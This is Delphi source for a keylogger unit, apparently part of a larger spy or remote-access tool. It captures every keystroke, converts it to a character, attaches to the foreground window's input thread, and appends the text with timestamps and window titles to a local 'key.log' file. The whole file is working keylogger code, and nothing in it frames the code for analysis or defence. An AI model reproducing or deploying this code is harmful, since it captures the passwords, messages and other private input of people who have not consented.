unit KeyLogger;

interface
uses
  Windows, ShellAPI, Messages, SysUtils, Classes;

procedure ProsesKeyLog(Key: Integer);
procedure OpenKeylogFile;
procedure CloseKeylogFile;
function GetKeylogFileName: string;
implementation
uses
  Utils;

var
  LogStream: TFileStream = nil;
  LastActiveWindow: HWND;


function GetCurrentWindowCaption: string;
begin
  SetLength(Result, 512);
  SetLength(Result, GetWindowText(GetForegroundWindow, PChar(Result), 512));
end;

function GetKeylogFileName: string;
begin
  Result := GetWorkPath + 'key.log'
end;

procedure OpenKeylogFile;
var
  Mode: Word;
begin
  if LogStream = nil then
  try
    if FileExists(GetKeylogFileName) then
      Mode := fmOpenReadWrite
    else
      Mode := fmCreate;
    LogStream := TFileStream.Create(GetKeylogFileName, Mode);
    LogStream.Seek(0, soFromEnd);
  except
    LogStream := nil;
  end;
end;

procedure CloseKeylogFile;
begin
  FreeAndNil(LogStream);
end;

procedure ProsesKeyLog(Key: Integer);

  function GetCharFromVKey(vkey: Word): string;
  var
     Keystate: TKeyboardState;
  begin
     GetKeyboardState(keystate);
     SetLength(Result, 2) ;
     case ToAscii(vkey, MapVirtualKey(vkey, 0), Keystate, @Result[1], 0)  of
       0: Result := '';
       1: SetLength(Result, 1) ;
       2: ;
       else
         Result := '';
     end;
  end;

  procedure WriteLog(const S: string);
  begin
    LogStream.Write(PChar(S)^, Length(S));
  end;

var
  LastWindowThreadId: DWord;
  CurrThreadId: DWord;
begin
  OpenKeylogFile;
  if LogStream = nil then
    Exit;

  if LastActiveWindow <> GetForegroundWindow then
  begin
    if LastActiveWindow <> 0 then
      LastWindowThreadId := GetWindowThreadProcessId(LastActiveWindow, nil)
    else
      LastWindowThreadId := 0;
      
    CurrThreadId := GetCurrentThreadId;

    if (LastWindowThreadId <> 0) and (LastWindowThreadId <> CurrThreadId) then
      AttachThreadInput(LastWindowThreadId, CurrThreadId, False);

    LastActiveWindow := GetForegroundWindow;
    
    LastWindowThreadId := GetWindowThreadProcessId(LastActiveWindow, nil);
    if LastWindowThreadId <> CurrThreadId then
      AttachThreadInput(LastWindowThreadId, CurrThreadId, True);

    WriteLog(FormatDateTime(sLineBreak + '"#" dd-mm-yyyy @ hh:nn ampm', Now) + ' - ' +
      GetCurrentWindowCaption + sLineBreak);
  end;

  WriteLog(GetCharFromVKey(Key));

end;

initialization
finalization
  CloseKeylogFile;
end.
